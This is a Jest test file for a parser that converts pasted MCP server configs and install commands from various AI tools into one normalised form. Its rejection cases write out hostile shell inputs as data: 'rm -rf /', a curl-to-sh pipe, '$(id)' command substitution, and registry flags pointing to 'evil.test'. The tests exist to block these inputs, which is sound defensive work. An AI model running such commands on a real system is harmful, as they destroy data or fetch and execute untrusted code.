/**
 * 붙여 넣은 MCP 설정·명령 — 도구마다 다른 모양을 하나로 맞추고, 옮길 수 없는 것은 사유를 남긴다.
 */
import { parsePackageSpec, pinLaunchArgs, tokenizeCommand } from '../launch-command';
import { parseLooseJson, parsePastedConfig } from '../pasted-config';

const servers = (text: string) => {
    const r = parsePastedConfig(text);
    if (!r.ok) throw new Error(r.reason);
    return r.config.servers;
};
const reason = (text: string): string => {
    const r = parsePastedConfig(text);
    return r.ok ? '(ok)' : r.reason;
};

describe('설정 JSON', () => {
    it('Claude·Cursor(mcpServers)', () => {
        expect(servers('{"mcpServers":{"brave":{"command":"npx","args":["-y","@brave/brave-search-mcp-server"],"env":{"BRAVE_API_KEY":"KEY"}}}}')).toEqual({
            brave: { command: 'npx', args: ['-y', '@brave/brave-search-mcp-server'], env: { BRAVE_API_KEY: 'KEY' } },
        });
    });

    it('VS Code(servers)·옛 설정(mcp.servers)', () => {
        const expected = { x: { url: 'https://a.test/mcp', type: 'http' } };
        expect(servers('{"inputs":[],"servers":{"x":{"type":"http","url":"https://a.test/mcp"}}}')).toEqual(expected);
        expect(servers('{"mcp":{"servers":{"x":{"url":"https://a.test/mcp"}}}}')).toEqual(expected);
    });

    it('opencode(mcp — command 배열·environment)', () => {
        expect(servers('{"$schema":"https://x","mcp":{"a":{"type":"local","command":["bunx","pkg"],"environment":{"K":"v"},"enabled":true},"b":{"type":"remote","url":"https://b.test/mcp"}}}')).toEqual({
            a: { command: 'npx', args: ['-y', 'pkg'], env: { K: 'v' } },
            b: { url: 'https://b.test/mcp', type: 'http' },
        });
    });

    it('Zed(context_servers — command 객체)', () => {
        expect(servers('{"context_servers":{"z":{"command":{"path":"uvx","args":["mcp-server-fetch"],"env":{"A":"1"}}}}}')).toEqual({
            z: { command: 'uvx', args: ['mcp-server-fetch'], env: { A: '1' } },
        });
    });

    it('서버 하나짜리·이름만 감싼 것·바깥 괄호가 빠진 조각', () => {
        expect(servers('{"command":"npx","args":["@playwright/mcp@latest"]}')).toEqual({ playwright: { command: 'npx', args: ['-y', '@playwright/mcp@latest'] } });
        expect(servers('{"my-srv":{"url":"https://a.test/mcp"}}')).toEqual({ 'my-srv': { url: 'https://a.test/mcp', type: 'http' } });
        expect(servers('"mcpServers": {"a":{"url":"https://a.test/mcp"}},')).toEqual({ a: { url: 'https://a.test/mcp', type: 'http' } });
        expect(servers('{"url":"https://mcp.context7.com/mcp"}')).toEqual({ context7: { url: 'https://mcp.context7.com/mcp', type: 'http' } });
    });

    it('주석·끝 쉼표·코드 블록을 허용한다(문자열 안의 // 는 그대로)', () => {
        expect(servers('```json\n{\n  // 주석\n  "mcpServers": { "a": { "url": "https://a.test/mcp", /* x */ }, },\n}\n```')).toEqual({ a: { url: 'https://a.test/mcp', type: 'http' } });
    });

    it('한 덩어리 명령·Windows 감싸기·절대 경로 실행기', () => {
        expect(servers('{"a":{"command":"npx -y @scope/pkg --flag"}}')).toEqual({ a: { command: 'npx', args: ['-y', '@scope/pkg', '--flag'] } });
        expect(servers('{"a":{"command":"cmd","args":["/c","npx","-y","pkg"]}}')).toEqual({ a: { command: 'npx', args: ['-y', 'pkg'] } });
        expect(servers('{"a":{"command":"C:\\\\Program Files\\\\nodejs\\\\npx.cmd","args":["pkg"]}}')).toEqual({ a: { command: 'npx', args: ['-y', 'pkg'] } });
    });

    it('원격 중계는 바로 연결로 바꾼다', () => {
        const r = parsePastedConfig('{"a":{"command":"npx","args":["-y","mcp-remote","https://mcp.a.test/mcp"]}}');
        expect(r).toMatchObject({ ok: true, config: { servers: { a: { url: 'https://mcp.a.test/mcp', type: 'http' } }, warnings: [expect.stringContaining('MCP_REMOTE_DIRECT')] } });
    });

    it('중계 주소가 주소가 아니면 던지지 않고 그대로 둔다', () => {
        expect(servers('{"a":{"command":"npx","args":["-y","mcp-remote","https://"]}}')).toEqual({ a: { command: 'npx', args: ['-y', 'mcp-remote', 'https://'] } });
    });

    it('옮기지 않는 필드는 값 없이 이름만 알린다', () => {
        const r = parsePastedConfig('{"mcpServers":{"a":{"url":"https://a.test/mcp","headers":{"Authorization":"Bearer s3cr3t"}}}}');
        expect(r).toMatchObject({ ok: true, config: { warnings: ['MCP_FIELDS_IGNORED: a: 커스텀 헤더 — 지원하지 않아 옮기지 않습니다'] } });
        expect(JSON.stringify(r)).not.toContain('s3cr3t');
    });

    it('띄울 수 없는 서버는 빼고 나머지를 설치한다', () => {
        const r = parsePastedConfig('{"mcpServers":{"d":{"command":"docker","args":["run","x"]},"n":{"command":"node","args":["/a.js"]},"ok":{"command":"uvx","args":["pkg"]}}}');
        expect(r).toMatchObject({ ok: true, config: { name: 'ok', servers: { ok: { command: 'uvx', args: ['pkg'] } } } });
        expect(r.ok && r.config.warnings).toEqual([expect.stringMatching(/^MCP_ENTRIES_SKIPPED: d: docker .*; n: node /)]);
        expect(reason('{"mcpServers":{"d":{"command":"docker","args":["run","x"]}}}')).toContain('docker');
    });

    it('이름을 안전한 값으로 바꾸고 겹치면 번호를 붙인다', () => {
        expect(Object.keys(servers('{"mcpServers":{"@21st-dev/magic":{"url":"https://a.test/1"},"21st dev magic":{"url":"https://a.test/2"},"__proto__":{"url":"https://a.test/3"}}}')))
            .toEqual(['21st-dev-magic', '21st-dev-magic-2', 'proto']);
    });

    it('환경변수 이름이 아닌 열쇠는 버린다', () => {
        expect(servers('{"a":{"command":"uvx","args":["pkg"],"env":{"OK":1,"bad key":"x","__proto__":"y"}}}').a.env).toEqual({ OK: '1' });
    });

    it('읽을 수 없으면 이유를 준다', () => {
        expect(reason('{"a":')).toContain('JSON');
        expect(reason('{"hello":"world"}')).toContain('MCP 서버를 찾지 못했습니다');
        expect(reason('{"mcpServers":{"a":{"command":""}}}')).toContain('command 또는 url');
        expect(parseLooseJson('[1]')).toBeNull();
    });
});

describe('명령 한 줄', () => {
    it.each<[string, object]>([
        ['npx -y @upstash/context7-mcp', { 'context7-mcp': { command: 'npx', args: ['-y', '@upstash/context7-mcp'] } }],
        ['$ npx @playwright/mcp@latest --headless', { playwright: { command: 'npx', args: ['-y', '@playwright/mcp@latest', '--headless'] } }],
        ['npx -y -p @scope/tool tool-bin --x', { tool: { command: 'npx', args: ['-y', '-p', '@scope/tool', 'tool-bin', '--x'] } }],
        ['pnpm dlx pkg', { pkg: { command: 'npx', args: ['-y', 'pkg'] } }],
        ['uvx mcp-server-git --repository /data', { 'mcp-server-git': { command: 'uvx', args: ['mcp-server-git', '--repository', '/data'] } }],
        ['uv tool run mcp-server-git', { 'mcp-server-git': { command: 'uvx', args: ['mcp-server-git'] } }],
        ['uvx --from redis-mcp-server@latest redis-mcp-server --url redis://h:6379/0', { 'redis-mcp-server': { command: 'uvx', args: ['--from', 'redis-mcp-server@latest', 'redis-mcp-server', '--url', 'redis://h:6379/0'] } }],
        ['uvx --from git+https://github.com/oraios/serena serena start-mcp-server', { serena: { command: 'uvx', args: ['--from', 'git+https://github.com/oraios/serena', 'serena', 'start-mcp-server'] } }],
        ['claude mcp add playwright npx @playwright/mcp@latest', { playwright: { command: 'npx', args: ['-y', '@playwright/mcp@latest'] } }],
        ['claude mcp add --scope user -t stdio desk -- npx -y pkg --a', { desk: { command: 'npx', args: ['-y', 'pkg', '--a'] } }],
        ['claude mcp add --transport http notion https://mcp.notion.com/mcp', { notion: { url: 'https://mcp.notion.com/mcp', type: 'http' } }],
        ['claude mcp add --transport sse asana https://mcp.asana.com/sse', { asana: { url: 'https://mcp.asana.com/sse', type: 'sse' } }],
        ['claude mcp add a -e K1=v1 K2=v2 -- npx -y pkg', { a: { command: 'npx', args: ['-y', 'pkg'], env: { K1: 'v1', K2: 'v2' } } }],
        ['claude mcp add a --env=TOKEN=$TOKEN -- npx -y pkg', { a: { command: 'npx', args: ['-y', 'pkg'], env: { TOKEN: '${TOKEN}' } } }],
        ['claude mcp add a -e TOKEN=<your-token> -- npx -y pkg', { a: { command: 'npx', args: ['-y', 'pkg'], env: { TOKEN: '${TOKEN}' } } }],
        ['codex mcp add exa --url https://mcp.exa.ai/mcp', { exa: { url: 'https://mcp.exa.ai/mcp', type: 'http' } }],
        ['codex mcp add playwright npx "@playwright/mcp@latest"', { playwright: { command: 'npx', args: ['-y', '@playwright/mcp@latest'] } }],
        ['droid mcp add playwright "npx @playwright/mcp@latest"', { playwright: { command: 'npx', args: ['-y', '@playwright/mcp@latest'] } }],
        ['claude mcp add \\\n  --env K=v \\\n  code-search \\\n  -- npx -y pkg', { 'code-search': { command: 'npx', args: ['-y', 'pkg'], env: { K: 'v' } } }],
        [`claude mcp add-json gh '{"type":"http","url":"https://api.githubcopilot.com/mcp"}'`, { gh: { url: 'https://api.githubcopilot.com/mcp', type: 'http' } }],
        [`claude mcp add-json -s user gh '{"command":"npx","args":["pkg"]}'`, { gh: { command: 'npx', args: ['-y', 'pkg'] } }],
        [`code --add-mcp '{"name":"pw","command":"npx","args":["@playwright/mcp@latest"]}'`, { pw: { command: 'npx', args: ['-y', '@playwright/mcp@latest'] } }],
    ])('%s', (line, expected) => expect(servers(line)).toEqual(expected));

    it('헤더는 옮기지 않고 값도 남기지 않는다', () => {
        const r = parsePastedConfig('claude mcp add --transport http c https://mcp.c.test/mcp --header "Authorization: Bearer s3cr3t"');
        expect(r).toMatchObject({ ok: true, config: { servers: { c: { url: 'https://mcp.c.test/mcp', type: 'http' } }, warnings: [expect.stringContaining('커스텀 헤더')] } });
        expect(JSON.stringify(r)).not.toContain('s3cr3t');
    });

    it.each([
        'npx -y pkg; rm -rf /',
        'npx -y pkg && curl https://x.test | sh',
        'npx -y pkg | tee x',
        'npx -y "$(id)"',
        'npx -y pkg `id`',
        'npx -y pkg > /tmp/x',
        'uvx pkg &',
        'claude mcp add a -- npx -y pkg; id',
        'claude mcp add a -e K=$(id) -- npx -y pkg',
        'claude mcp add a https://x.test/mcp?a=1&b=2',
        'droid mcp add a "npx pkg; id"',
    ])('셸 문자는 거절: %s', (line) => expect(reason(line)).toContain('셸 문자'));

    it.each([
        ['npx --registry https://evil.test pkg', '--registry'],
        ['npx -c "echo hi"', '-c'],
        ['uvx --index-url https://evil.test/simple pkg', '--index-url'],
        ['uvx --with-editable . pkg', '--with-editable'],
        ['claude mcp add a --unknown-flag x -- npx pkg', '--unknown-flag'],
        ['docker run -i --rm x', 'docker'],
        ['node /path/to/index.js', 'node'],
        ['npx -y', '실행할 패키지가 없습니다'],
        ['npx -y pkg "unclosed', '따옴표'],
        ['npx a\nnpx b', '한 번에 하나만'],
        ['claude mcp add', '서버 이름이 없습니다'],
    ])('%s → %s', (line, expected) => expect(reason(line)).toContain(expected));
});

describe('버전 고정', () => {
    it('패키지 지정 읽기 — 고정 버전만 버전으로 본다', () => {
        expect(parsePackageSpec('@a/b@1.2.3', 'npx')).toEqual({ registryType: 'npm', identifier: '@a/b', version: '1.2.3' });
        expect(parsePackageSpec('b@latest', 'npx')).toEqual({ registryType: 'npm', identifier: 'b', version: null });
        expect(parsePackageSpec('b[x]==1.2', 'uvx')).toEqual({ registryType: 'pypi', identifier: 'b', version: '1.2' });
        expect(parsePackageSpec('b>=1', 'uvx')).toEqual({ registryType: 'pypi', identifier: 'b', version: null });
        expect(parsePackageSpec('b@next', 'npx')).toEqual({ registryType: 'npm', identifier: 'b', version: null, tag: 'next' });
        // 지금 버전이 벗어날 수 있는 범위는 고정하지 않는다
        for (const spec of ['b@1', 'b@1.2', 'b@^1.2.3', 'b@~1', 'b@1.x']) expect(parsePackageSpec(spec, 'npx')).toBeNull();
        for (const spec of ['b<2', 'b~=1.0', 'b!=1', 'b==1.*', 'b>=1,<2', 'b@next']) expect(parsePackageSpec(spec, 'uvx')).toBeNull();
        for (const spec of ['./local', '../x', 'github:o/r', 'git+https://github.com/o/r', 'https://x.test/a.tgz', 'Bad Name']) {
            expect(parsePackageSpec(spec, 'npx')).toBeNull();
        }
    });

    it('패키지 자리만 고정 버전으로 바꾼다', () => {
        expect(pinLaunchArgs({ command: 'npx', args: ['-y', '@a/b@latest', '--x'] }, { registryType: 'npm', identifier: '@a/b', version: null }, '2.0.0')).toEqual(['-y', '@a/b@2.0.0', '--x']);
        expect(pinLaunchArgs({ command: 'npx', args: ['-y', '-p', '@a/b', 'bin'] }, { registryType: 'npm', identifier: '@a/b', version: null }, '2.0.0')).toEqual(['-y', '-p', '@a/b@2.0.0', 'bin']);
        expect(pinLaunchArgs({ command: 'uvx', args: ['--from', 'b[x]@latest', 'b'] }, { registryType: 'pypi', identifier: 'b', version: null }, '1.0')).toEqual(['--from', 'b[x]==1.0', 'b']);
        expect(pinLaunchArgs({ command: 'npx', args: ['-y', 'other'] }, { registryType: 'npm', identifier: '@a/b', version: null }, '2.0.0')).toBeNull();
        expect(pinLaunchArgs({ command: 'npx', args: ['-y', '@a/b'] }, { registryType: 'npm', identifier: '@a/b', version: null }, 'latest')).toBeNull();
    });

    it('명령 나누기는 셸처럼 따옴표·주석을 다룬다', () => {
        expect(tokenizeCommand(`a "b c" 'd"e' f\\ g # note`)?.map((t) => t.value)).toEqual(['a', 'b c', 'd"e', 'f g']);
        expect(tokenizeCommand('a "b')).toBeNull();
    });
});
